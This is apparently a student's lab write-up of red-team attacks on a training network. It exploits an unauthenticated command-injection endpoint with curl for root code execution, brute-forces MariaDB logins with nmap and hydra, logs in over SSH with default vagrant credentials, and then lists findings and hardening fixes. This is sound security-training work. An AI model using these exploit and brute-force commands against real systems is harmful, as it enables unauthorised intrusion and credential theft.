# Red-team attacks from the `red` machine

**[→ How to test](lesson-2-answers.md#how-to-test)**

All of this was run from **red** (192.168.62.66) on the fake internet, before the
network-segmentation firewall was built (see
[network-segmentation-firewall.md](./network-segmentation-firewall.md)). Lesson-1
facts are in [network-overview.md](./network-overview.md).

> **Browser note.** red is headless (no GUI), so I use `curl` instead of a
> graphical browser. `curl http://www.cybersec.internal/` is the command-line
> equivalent of typing that URL in Firefox; `-X POST -d ...` replaces filling in
> a form. Everything below would work identically from a browser on a GUI Kali.

---

## 0. Can red reach everything? (lesson-1 recap)

Yes. From red, all 10 lab addresses answer ping **before** segmentation:

```
192.168.62.254 ok   192.168.62.253 ok   192.168.62.42  ok
172.30.255.254 ok   172.30.0.4     ok   172.30.0.10    ok
172.30.0.15    ok   172.30.0.123   ok   172.10.10.254  ok   172.10.10.123 ok
```

- **Routes to add on red:** none. red has one interface on the fake internet and a
  default route to isprouter. isprouter already knows the routes to both internal
  LANs (`172.30.0.0/16 via 192.168.62.253`, `172.10.10.0/24 via 192.168.62.42`),
  so red reaches everything through its default gateway.
- **Default gateway of red:** 192.168.62.254 (isprouter).
- **Does red have internet?** Yes. isprouter NATs (masquerades) red's traffic out
  of its VirtualBox NAT uplink. It is possible precisely because isprouter is the
  one machine with a leg in the real-internet NAT network and performs source NAT
  for the whole fake internet.

---

## 1. Browse to http://www.cybersec.internal

```bash
curl -s http://www.cybersec.internal/
```

Returns the company homepage: `<title>Welcome to Example Test Environment</title>`,
`<h1>Welcome to the cybersec webserver!</h1>`. DNS resolves `www.cybersec.internal`
→ 172.30.0.10 through unbound on isprouter, which forwards the `cybersec.internal`
zone to BIND on dns (172.30.0.4).

## 2. Browse to http://www.cybersec.internal/cmd — the insecure app

`/cmd` is an HTML page titled **"Command Injection"** with two forms, *Ping a
device* and *Exec*. Its JavaScript (`/cmd/assets/javascript/index.js`) shows the
API:

```js
fetch("/ping", {method:"post", body: JSON.stringify({ip})})     // Ping a device
fetch("/exec", {method:"post", body: JSON.stringify({cmd})})    // Exec
```

So the backend takes a **JSON** body. Apache reverse-proxies `/cmd`, `/exec` and
`/assets` to a Java app on `localhost:8000` (and `/services` to Flask on `:9200`).
`/ping` is **not** in the proxy config, so it 404s through Apache; `/exec` is
proxied and works.

### Exploit: unauthenticated remote code execution as root

```bash
curl -s -X POST http://www.cybersec.internal/exec \
     -H 'Content-Type: application/json' -d '{"cmd":"id"}'
# {"output":"uid=0(root) gid=0(root) groups=0(root) context=...unconfined_service_t:s0\n"}

curl -s -X POST http://www.cybersec.internal/exec \
     -H 'Content-Type: application/json' -d '{"cmd":"uname -a"}'
# {"output":"Linux web 5.14.0-687.42.1.el9_8.x86_64 ... AlmaLinux ...\n"}
```

The `cmd` field is passed straight to a shell. **No authentication, no input
filtering, and the service runs as root.** From here an attacker can read any
file, add users, or pivot. I verified the pivot: `web` can open
`172.30.0.15:3306`, i.e. from this RCE you reach the internal database. This is
the single most dangerous finding in the lab: one unauthenticated HTTP request =
root on a company server + a foothold inside the LAN.

## 3. Default nmap scan on all machines

```bash
nmap -Pn 172.30.0.4 172.30.0.10 172.30.0.15 172.30.0.123 \
         192.168.62.253 192.168.62.254 192.168.62.42 172.10.10.123
```

| Host                         | Open ports (default top-1000)                     |
|------------------------------|---------------------------------------------------|
| dns 172.30.0.4               | 22, 53                                             |
| **web 172.30.0.10**          | 22, 80, 111, 8000, 9200                            |
| **database 172.30.0.15**     | 22, 3306                                           |
| employee 172.30.0.123        | 22                                                 |
| companyrouter 192.168.62.253 | 22, 111                                            |
| isprouter 192.168.62.254     | 22, 53                                             |
| homerouter 192.168.62.42     | 22, 111                                            |
| remote-employee 172.10.10.123| 22, 111                                            |

`-Pn` skips host discovery (treat every host as up). The interesting hosts are
**web** (lots of web services) and **database** (3306/mysql).

## 4. Service / banner enumeration (`-sV`)

```bash
nmap -Pn -sV -p 22,80,3306,8000,9200 172.30.0.10
nmap -Pn -sV -p 22,3306 172.30.0.15
```

| Host:port          | Service / version detected                     |
|--------------------|------------------------------------------------|
| web:22             | OpenSSH 9.9 (protocol 2.0)                      |
| web:80             | **Apache httpd 2.4.62 (AlmaLinux)**            |
| web:8000           | (Java/Vert.x app — nmap guessed "rtsp")        |
| web:9200           | **Werkzeug httpd 3.1.9 (Python 3.9.25)** = Flask dev server |
| database:22        | OpenSSH 9.3                                     |
| **database:3306**  | **MariaDB 5.5.5-10.11.11** (the `5.5.5-` is a MariaDB marker; real version = **10.11.11**) |

### 4a. Database software and version

**MariaDB 10.11.11** on database (172.30.0.15:3306), confirmed with the
`mysql-info` script:

```bash
nmap -Pn -p3306 --script mysql-info 172.30.0.15
#   Version: 5.5.5-10.11.11-MariaDB
#   Auth Plugin Name: mysql_native_password
```

### 4b. Brute-forcing the database

A real attacker would use a large wordlist (`rockyou.txt`, or the lists from
SecLists). For the lab I used a tiny demo list that includes the likely
candidates. Both an nmap NSE script and hydra recovered the credentials:

```bash
# nmap's built-in brute script
nmap -Pn -p3306 --script mysql-brute 172.30.0.15
#   Accounts:  toor:summer - Valid credentials

# hydra (https://github.com/vanhauser-thc/thc-hydra)
hydra -l toor -P wordlist.txt mysql://172.30.0.15 -I -f
#   [3306][mysql] host: 172.30.0.15   login: toor   password: summer
```

- **`toor:summer`** is valid and works **remotely** (the user is `toor@%`).
- `root` was **not** brute-forced: in MariaDB `root` exists only as `root@localhost`,
  so it cannot log in over the network at all — a small but real hardening detail.

Logged in from red with `toor:summer`, the databases are visible
(`db_services`, plus the usual `mysql`, `information_schema`, …) and
`select user,host from mysql.user` confirms `toor@%` and `root@localhost`.

Suggested wordlists for real work: `/usr/share/wordlists/rockyou.txt` (Kali),
or SecLists `Passwords/Common-Credentials/10-million-password-list-top-1000.txt`.

### 4c. SSH from red with vagrant/vagrant — possible?

**Yes.** Every lab VM keeps the default Vagrant credentials:

```bash
sshpass -p vagrant ssh vagrant@172.30.0.123   # -> logged in to employee as vagrant
```

This worked to every reachable machine (before segmentation). Combined with
passwordless sudo on the boxes, one known default password = root everywhere.

### 4d. Web server software on web

**Apache httpd 2.4.62** on port 80 (see §4). It is a **reverse proxy** in front of
two app servers (details in §6).

## 5. `nmap -sC` (default scripts)

```bash
nmap -Pn -sC -p 22,80,8000,9200 172.30.0.10
```

`-sC` runs nmap's **default NSE script set** (equivalent to `--script=default`):
safe, mostly-non-intrusive scripts for extra enumeration. Notable output:

```
22/tcp  ssh-hostkey: 256 ... (ECDSA) / (ED25519)
80/tcp  http-title: Welcome to Example Test Environment
        http-methods: Potentially risky methods: TRACE      <- HTTP TRACE enabled (XST risk)
8000/tcp http-title: Command Injection                      <- the vulnerable app, also directly exposed
```

So `-sC` already flags two issues without any manual work: the risky **TRACE**
method on Apache, and the "Command Injection" app sitting directly on :8000.

## 6. Blue-team: how is the web server actually configured?

Logged in to **web** (172.30.0.10) to inspect it from the inside. Full picture:

### Software stack

| Layer            | Software                                   | Where                                    |
|------------------|--------------------------------------------|------------------------------------------|
| Front web server | **Apache httpd 2.4.62** (`rpm -q httpd`)   | port 80, `/etc/httpd/conf/httpd.conf`    |
| App server 1     | **Java** app (`/usr/bin/java`), a **Vert.x** fat-jar | `/opt/insecurewebapp/app.jar`, port 8000 |
| App server 2     | **Python 3.9 / Flask** (Werkzeug dev server) | `/opt/flask/app.py`, port 9200           |
| Database (remote)| MariaDB on 172.30.0.15                      | used by the Flask app                    |

There is **no PHP, no .NET/C#, no Node.js.** The dynamic parts are Java and Python.

### Static vs dynamic content

- **Static:** the homepage `/` is a single file `/var/www/html/index.html`
  (`DocumentRoot /var/www/html`), served directly by Apache. That is the only
  static content.
- **Dynamic (reverse-proxied):** Apache forwards specific paths to the app servers:

  ```apache
  # /etc/httpd/conf/httpd.conf
  ServerName www.cybersec.internal
  DocumentRoot "/var/www/html"
  ProxyPass "/services" "http://localhost:9200"   # Flask app (DB status page)
  ProxyPass "/cmd"      "http://localhost:8000/"  # Java "Command Injection" app
  ProxyPass "/assets"   "http://localhost:8000/assets"
  ProxyPass "/exec"     "http://localhost:8000/exec"
  ```

  (Note a copy/paste bug in the lab config: line 68 is
  `ProxyPassReverse "/aaa"` instead of `/cmd`, a mismatched reverse mapping.)

### The Java app (`/opt/insecurewebapp/app.jar`)

`unzip -p app.jar META-INF/MANIFEST.MF` →

```
Main-Class:     io.vertx.core.Launcher
Main-Verticle:  be.programming101.dt.web.WebServer
```

An **Eclipse Vert.x** application (`be.programming101.dt.*`) listening on
`*:8000`. It exposes the `/ping` and `/exec` endpoints from §2 — the command
injection lives here. It runs via a systemd unit **as root**.

### The Flask app (`/opt/flask/app.py`)

```python
app.run(host='0.0.0.0', port=9200, debug=True)     # dev server, DEBUG ON, all interfaces
connection = mysql.connector.connect(host='172.30.0.15',
    database='db_services', user='toor', password='summer')   # DB creds in source
```

It renders `/services`, a page that shows whether the DB connection works.
Problems: **debug mode exposes the Werkzeug interactive debugger**, it binds
**0.0.0.0** (not localhost), and the **database password is hard-coded in the
source**.

### Are systemd unit files used? Yes.

Two custom units in `/etc/systemd/system/`, both **enabled** (start at boot):

```ini
# flaskapp.service
Description = start script for flask app in dev mode
ExecStart = /usr/bin/python3 /opt/flask/app.py

# insecurewebapp.service
Description = start script for insecurewebapp
ExecStart = /usr/bin/java -server -Xms128m -Xmx512m -jar /opt/insecurewebapp/app.jar
```

Apache itself runs from the distro's `httpd.service`.

> I fixed a bug in `flaskapp.service` during lesson 1: it pointed at
> `/usr/bin/python`, which doesn't exist on AlmaLinux 9 (only `python3`), so the
> service was dead and `/services` returned 503. See
> [network-overview.md §11](./network-overview.md#11-what-i-had-to-repair-to-get-the-lab-working).

---

## 7. Findings summary (insecure stuff noticed)

| # | Finding                                                                                | Severity |
|---|----------------------------------------------------------------------------------------|----------|
| 1 | **Unauthenticated RCE as root** via `/exec` (and :8000 directly) on web                 | critical |
| 2 | **No network firewall**: the whole fake internet can reach every internal port          | critical |
| 3 | Flask runs with `debug=True` on 0.0.0.0:9200 (Werkzeug debugger exposed)                 | high     |
| 4 | **Weak DB creds** `toor:summer`, brute-forceable; password hard-coded in `app.py`        | high     |
| 5 | **Default SSH creds** `vagrant:vagrant` + passwordless sudo on every host                | high     |
| 6 | MariaDB listens on 0.0.0.0:3306, reachable from outside                                  | high     |
| 7 | DNS zone transfer allowed to anyone (see [dns-zone-transfer.md](./dns-zone-transfer.md)) | medium   |
| 8 | Apache `TRACE` method enabled (cross-site tracing)                                        | low      |
| 9 | rpcbind (111) exposed on hosts that don't need it                                        | low      |

Fix direction: §2 is the network-segmentation firewall in the next doc (hides the
internal attack surface from the fake internet). The host-level fixes (disable
Flask debug, rotate/limit DB users, bind services to localhost, remove the RCE
app, change default passwords, restrict zone transfers) are **host-based**
hardening and complementary — network segmentation alone does not fix the RCE for
someone already inside the LAN.
